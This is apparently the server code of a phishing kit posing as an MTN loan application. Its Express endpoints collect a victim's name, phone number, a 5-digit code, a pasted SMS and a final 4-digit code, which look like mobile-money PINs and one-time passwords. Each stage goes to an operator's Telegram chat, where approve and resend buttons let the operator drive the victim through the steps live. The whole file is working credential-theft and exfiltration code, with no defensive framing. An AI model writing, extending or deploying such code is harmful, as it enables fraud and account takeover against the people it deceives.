const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- FILE STORAGE SETUP ---
const DATA_FILE = path.join(__dirname, 'status.json');

function readData() {
    if (fs.existsSync(DATA_FILE)) {
        try {
            return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8'));
        } catch (e) {
            return { status: 'pending', stage: 1, application: {} };
        }
    }
    return { status: 'pending', stage: 1, application: {} };
}

function writeData(data) {
    fs.writeFileSync(DATA_FILE, JSON.stringify(data));
}

// --- TELEGRAM BOT INTEGRATION ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

function generateMessageText(appData, status, stage) {
    let statusText = '';
    if (status === 'approved') statusText = '✅ *STATUS: APPROVED*';
    else if (status === 'rejected') statusText = '❌ *STATUS: REJECTED*';
    else if (status === 'resend') statusText = '🔄 *STATUS: RESEND REQUESTED*';
    else if (status === 'inactive') statusText = '⛔ *STATUS: INACTIVE*';
    else statusText = '⏳ *STATUS: PENDING*';

    let smsSection = '';
    if (appData.sms) {
        smsSection = `\n💬 *Pasted SMS:* \n\`${appData.sms}\`\n`;
    }

    let finalCodeSection = '';
    if (appData.finalCode) {
        finalCodeSection = `\n🔑 *Final 4-Digit Code:* ${appData.finalCode}\n`;
    }

    return `
🚨 *MTN Loan Application* 🚨
*Stage:* ${stage}/3

👤 *Name:* ${appData.firstName} ${appData.lastName}
📞 *Phone:* ${appData.phone}
🔑 *Initial 5-Digit Code:* ${appData.code}
${smsSection}${finalCodeSection}
${statusText}
`;
}

// 1. Initial Submission
app.post('/api/submit-initial', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;
    const appData = { firstName, lastName, phone, code, sms: null, finalCode: null };
    writeData({ status: 'pending', stage: 1, application: appData });

    const messageText = generateMessageText(appData, 'pending', 1);
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 2. SMS Submission
app.post('/api/submit-sms', async (req, res) => {
    const { sms } = req.body;
    const data = readData();
    data.application.sms = sms;
    data.status = 'pending';
    data.stage = 2; // Stage 2
    writeData(data);

    const messageText = generateMessageText(data.application, 'pending', 2);
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }],
            [{ text: "🔄 RESEND SMS", callback_data: "resend" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 3. Final Submission
app.post('/api/submit-final', async (req, res) => {
    const { finalCode } = req.body;
    const data = readData();
    data.application.finalCode = finalCode;
    data.status = 'pending';
    data.stage = 3; // Stage 3
    writeData(data);

    const messageText = generateMessageText(data.application, 'pending', 3);
    
    // Buttons for the final approval stage
    const replyMarkup = {
        inline_keyboard: [
            [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "🔄 RESEND", callback_data: "resend" }],
            [{ text: "⛔ INACTIVE", callback_data: "inactive" }]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// Endpoints for polling and resetting
app.get('/api/status', (req, res) => {
    const data = readData();
    res.json({ status: data.status });
});

app.post('/api/reset-status', (req, res) => {
    const data = readData();
    data.status = 'pending';
    writeData(data);
    res.json({ success: true });
});

// Webhook for Telegram
app.post('/api/telegram-webhook', (req, res) => {
    const { callback_query } = req.body;
    
    if (callback_query) {
        const action = callback_query.data; 
        const messageId = callback_query.message.message_id;
        const chatId = callback_query.message.chat.id;
        
        const data = readData();
        
        // Update status
        if (action === 'approve') data.status = 'approved';
        else if (action === 'reject') data.status = 'rejected';
        else if (action === 'resend') data.status = 'resend';
        else if (action === 'inactive') data.status = 'inactive';
        
        writeData(data);

        const updatedText = generateMessageText(data.application, data.status, data.stage);

        // Clear buttons if final action (approve/inactive), keep them if resend
        let inlineKeyboard = [];
        if (action === 'resend') {
             // Keep the original buttons so you can try again after they paste a new SMS
             if (data.stage === 2) {
                 inlineKeyboard = [
                    [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "❌ REJECT", callback_data: "reject" }],
                    [{ text: "🔄 RESEND SMS", callback_data: "resend" }]
                ];
             } else if (data.stage === 3) {
                 inlineKeyboard = [
                    [{ text: "✅ APPROVE", callback_data: "approve" }, { text: "🔄 RESEND", callback_data: "resend" }],
                    [{ text: "⛔ INACTIVE", callback_data: "inactive" }]
                ];
             }
        }

        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                text: updatedText,
                parse_mode: 'Markdown',
                reply_markup: { inline_keyboard: inlineKeyboard } 
            })
        }).catch(err => console.error("Error updating Telegram message:", err));

        res.sendStatus(200);
    } else {
        res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});